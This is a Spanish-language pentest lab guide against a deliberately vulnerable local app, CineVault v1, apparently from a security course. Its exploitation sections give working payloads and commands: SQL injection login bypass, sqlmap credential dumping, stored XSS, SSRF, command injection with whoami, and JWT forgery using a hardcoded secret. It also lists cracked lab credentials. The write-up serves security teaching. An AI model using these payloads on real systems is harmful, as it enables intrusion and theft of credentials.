# Guía de Pruebas de Penetración — CineVault v1 (Vulnerable)

> Laboratorio OWASP Top 10 sobre la aplicación **CineVault v1** (`cinevault/v1-vulnerable`).
> Esta guía documenta el entorno, la ejecución de cada prueba y los resultados reales obtenidos.
> Todas las evidencias se encuentran en `cinevault/tests/pentest-v1/evidencias/`.

---

## 1. Alcance y autorización

| Campo | Valor |
|---|---|
| Aplicación objetivo | CineVault v1 (`v1-vulnerable`) |
| URL objetivo | `http://localhost:3000` |
| Almacén de datos | MySQL 8.4.11 en contenedor Docker `cinevault-mysql` (puerto `3306`) |
| Tipo de prueba | Black-box + white-box (código fuente disponible para localizar rutas) |
| Estado del entorno | Servidor arrancado, BD restaurada a seed limpio (`database/cinevault_v1.sql`) |
| Herramientas | `nmap 7.80`, `nikto 2.1.6` (Docker), `sqlmap 1.10.7`, `curl`, `node`, `pwsh` |

**Usuarios del seed inicial (BD limpia):**

| id | email | rol | password (hash MD5) |
|---|---|---|---|
| 1 | admin@cinevault.com | admin | `21232f297a57a5a743894a0e4a801fc3` |
| 2 | usuario1@cinevault.com | user | `25280d36524a8df9d679d549677579726` |
| 3 | usuario2@cinevault.com | user | `5f4dcc3b5aa765d61d8327deb882cf99` |
| 4 | test@cinevault.com | user | `098f6bcd4621d373cade4e832627b4f6` |

---

## 2. Preparación del entorno

### 2.1 Requisitos
- Docker Desktop activo (contenedor `cinevault-mysql`, `mysql:8`).
- Node.js 22 + npm (dependencias de `v1-vulnerable` instaladas con `npm install`).
- Python 3.13 con `sqlmap` (`pip install sqlmap`).
- `nmap` instalado. `nikto` se ejecuta vía Docker (no existe paquete nativo en Windows).

### 2.2 Levantar la aplicación vulnerable
```bash
# 1) BD con seed limpio
docker exec -i cinevault-mysql mysql -uroot -proot cinevault < database/cinevault_v1.sql

# 2) Servidor
cd cinevault/v1-vulnerable
Start-Process node server.js            # Windows/pwsh
node server.js                          # Linux/Mac
```

Comprobación: `curl http://localhost:3000/health` debe responder `200`.

---

## 3. Fase 1 — Reconocimiento

### 3.1 Escaneo de puertos y servicios (`nmap`)
```
nmap -sV -p 3000,3306 127.0.0.1
```
| Puerto | Servicio |
|---|---|
| 3000/tcp | `Node.js (Express middleware)` |
| 3306/tcp | MySQL 8.4.11 (`caching_sha2_password`) |

**Hallazgos de `nmap --script=http-headers` / `http-methods`:**
- Cabecera `X-Powered-By: Express` (divulga tecnología).
- Cookie `connect.sid` **sin** `HttpOnly`, `SameSite` ni `Secure`.
- Métodos HTTP habilitados: `GET HEAD POST OPTIONS` (no se exponen `PUT/DELETE`).

### 3.2 Escaneo de vulnerabilidades web (`nikto` vía Docker)
```bash
docker run --rm containers4pentesters/nikto -h http://host.docker.internal:3000
```
| Hallazgo nikto | Riesgo |
|---|---|
| Cookie `connect.sid` sin flag `secure` | Medio |
| Cookie `connect.sid` sin flag `httponly` | Medio (robo por XSS) |
| Falta `X-Frame-Options` (clickjacking) | Medio |
| Falta `X-Content-Type-Options` (MIME sniffing) | Bajo |
| `/login/` expuesto (OSVDB-3092) | Informativo |
| Leak de inodes vía `ETag` | Bajo |

**Evidencia:** `evidencias/01-nmap.txt`, `evidencias/02-nikto.txt`

---

## 4. Fase 2 — Explotación manual

### 4.1 SQL Injection — Bypass de autenticación (OWASP A03)
El `POST /login` concatena el email sin parámetros (véase `server.js:165`).

**Payload:**
```
POST /login
email=' OR '1'='1'-- -&password=x
```
**Resultado:** `HTTP 302` → `Location: /perfil/1` con cookie `token` firmada con `rol: "admin"` (escalada a administrador sin credenciales).

### 4.2 Stored XSS (OWASP A03 — Inyección)
El comentario se guarda y renderiza sin escapar (`<p>${texto}</p>`).

**Payload:**
```
POST /pelicula/550/comentario
texto=<script>alert(document.cookie)</script>
```
**Resultado:**
- BD (comentario `82`): `<script>alert(document.cookie)</script>` almacenado crudo.
- Renderizado en la página: `<p><script>alert(document.cookie)</script></p>` — se ejecuta en el navegador de la víctima.

> Nota: `/pelicula/1` devuelve HTTP 500 (el ID no existe en TMDB); se usó `/pelicula/550` (Fight Club) que responde 200.

### 4.3 Broken Access Control — IDOR en /perfil/:id (OWASP A01)
El perfil valida solo el JWT (que exista), no que `req.params.id` pertenezca al usuario autenticado (`server.js:258-259`).

**Pasos:**
1. Login como `usuario2@cinevault.com` / `password` → token con `id:3, rol:user`.
2. `GET /perfil/1` con la cookie de usuario2 → **HTTP 200** mostrando `admin@cinevault.com` (perfil del admin).

### 4.4 Server-Side Request Forgery — SSRF (OWASP A10)
`POST /import-image` descarga el `url` indicado sin validar destino (`server.js:424`).

**Payload:**
```
POST /import-image
url=http://127.0.0.1:3000/health
```
**Resultado:** `{"success":true,"filename":"b1891361c5999c6a.img","contentLength":54}`. El archivo guardado en `public/uploads/` contiene la respuesta interna:
```json
{"status":"ok","timestamp":"2026-08-01T02:45:31.860Z"}
```
Confirma acceso a servicios internos / red local a través del servidor.

### 4.5 Command Injection — RCE (OWASP A08)
`POST /thumbnail` arma `ffmpeg -i "<archivo>" -frames:v 1 thumb.jpg` con `exec()` sin escapar (`server.js:452`).

**Payload:**
```
POST /thumbnail
archivo=x.mp4" & whoami & echo "
```
**Resultado (stdout del servidor):**
```
"stdout":"terry-rex\\microsoft\r\n\"\" -frames:v 1 thumb.jpg\r\n"
```
La salida de `whoami` (`terry-rex\microsoft`) se devuelve al atacante → **ejecución remota de comandos confirmada** (aunque `ffmpeg` no esté instalado, la inyección del comando `whoami` funciona).

**Evidencia:** `evidencias/03-explotacion-manual.txt`, `evidencias/03-xss-render.txt`

---

## 5. Fase 3 — SQLi automatizado con sqlmap

### 5.1 Detección de la inyección
```
sqlmap -r login-request.txt -p email --technique=BE --batch
```
**Resultado:** el parámetro `email` es inyectable con dos técnicas:
- **boolean-based blind** (`AND 7852=7852`)
- **error-based** `EXTRACTVALUE` (MySQL ≥ 5.1)

### 5.2 Enumeración de bases de datos
```
sqlmap -r login-request.txt -p email --technique=BE --dbs --batch
```
BD encontradas: `cinevault`, `information_schema`, `mysql`, `performance_schema`, `sys`.

### 5.3 Descubrimiento de credenciales (dump)
```
sqlmap -r login-request.txt -p email --technique=BE -D cinevault -T usuarios --dump --batch
```
**Credenciales extraídas (hashes MD5 descifrados por sqlmap):**

| email | password en claro | rol |
|---|---|---|
| admin@cinevault.com | `admin` | admin |
| usuario2@cinevault.com | `password` | user |
| test@cinevault.com | `test` | user |
| usuario1@cinevault.com | *hash no descifrado* | user |

Con `admin/admin` puede iniciarse sesión directamente en `/login` y llegar al panel de administración.

**Evidencia:** `evidencias/04-sqlmap.txt` (salida cruda), `evidencias/04-sqlmap-resumen.txt` (resumen), `evidencias/sqlmap-out/` (CSV).

---

## 6. Fase 4 — Hallazgos adicionales

### 6.1 Forja de JWT (OWASP A02)
El token se firma con el secret por defecto `cinevault-jwt-secret-key` (`server.js:81,184`).

```bash
cd v1-vulnerable
node -e "console.log(require('jsonwebtoken').sign({id:1,email:'admin@cinevault.com',rol:'admin'},'cinevault-jwt-secret-key',{expiresIn:'24h'}))"
curl -s -i -b "token=<TOKEN>" http://localhost:3000/admin/dashboard
```
**Resultado:** `HTTP 200` — acceso al panel admin (`/admin/dashboard`, `/admin/users`, `/admin/comments`, `/admin/reports`) sin pasar por login. Si el servidor usa el secret hardcodeado (no `process.env.JWT_SECRET`), el token es aceptado por `jwt.verify`.

**Evidencia:** `evidencias/05-forja-jwt.txt`

---

## 7. Resumen de vulnerabilidades encontradas

| # | Vulnerabilidad | OWASP Top 10 | Impacto | Confirmada |
|---|---|---|---|---|
| 1 | SQLi en login (bypass auth) | A03 Inyección | Acceso admin | Sí |
| 2 | SQLi automatizada (sqlmap) | A03 Inyección | Robo de credenciales | Sí |
| 3 | Stored XSS en comentarios | A03 Inyección | Ejecución en víctimas | Sí |
| 4 | IDOR en `/perfil/:id` | A01 Broken Access Control | Lectura de perfiles ajenos | Sí |
| 5 | SSRF en `/import-image` | A10 SSRF | Acceso a red interna | Sí |
| 6 | RCE en `/thumbnail` | A08 Deserialización/Inyección de comandos | Control del servidor | Sí |
| 7 | Forja de JWT (secret por defecto) | A02 Broken Authentication | Escalada a admin | Sí |
| 8 | Cabeceras de seguridad ausentes | A05 Misconfiguration | Clickjacking, sniffing | Sí |
| 9 | Cookies de sesión sin flags | A05 Misconfiguration | Robo de sesión | Sí |

Todas las mitigaciones están documentadas en `v1-vulnerable/docs/Documentacion-vulnerabilidades.md` y su implementación segura está en **CineVault v2**.

---

## 8. Restauración del entorno (estado final)

Para dejar el laboratorio en estado reproducible (BD limpia y servidor apagado):

```bash
# 1) Apagar servidor
$conn = Get-NetTCPConnection -LocalPort 3000 -State Listen
Stop-Process -Id $conn.OwningProcess

# 2) Restaurar seed limpio
docker exec -i cinevault-mysql mysql -uroot -proot cinevault < database/cinevault_v1.sql
```

---

## 9. Referencias

- `v1-vulnerable/docs/Documentacion-vulnerabilidades.md` — detalle técnico y mitigaciones por vulnerabilidad.
- `v1-vulnerable/server.js` — código vulnerable (rutas citadas en cada sección).
- `database/cinevault_v1.sql` — dump de la BD vulnerable (seed original).
- `tests/pentest-v1/` — scripts reproducibles (`01`–`05`) y evidencias.
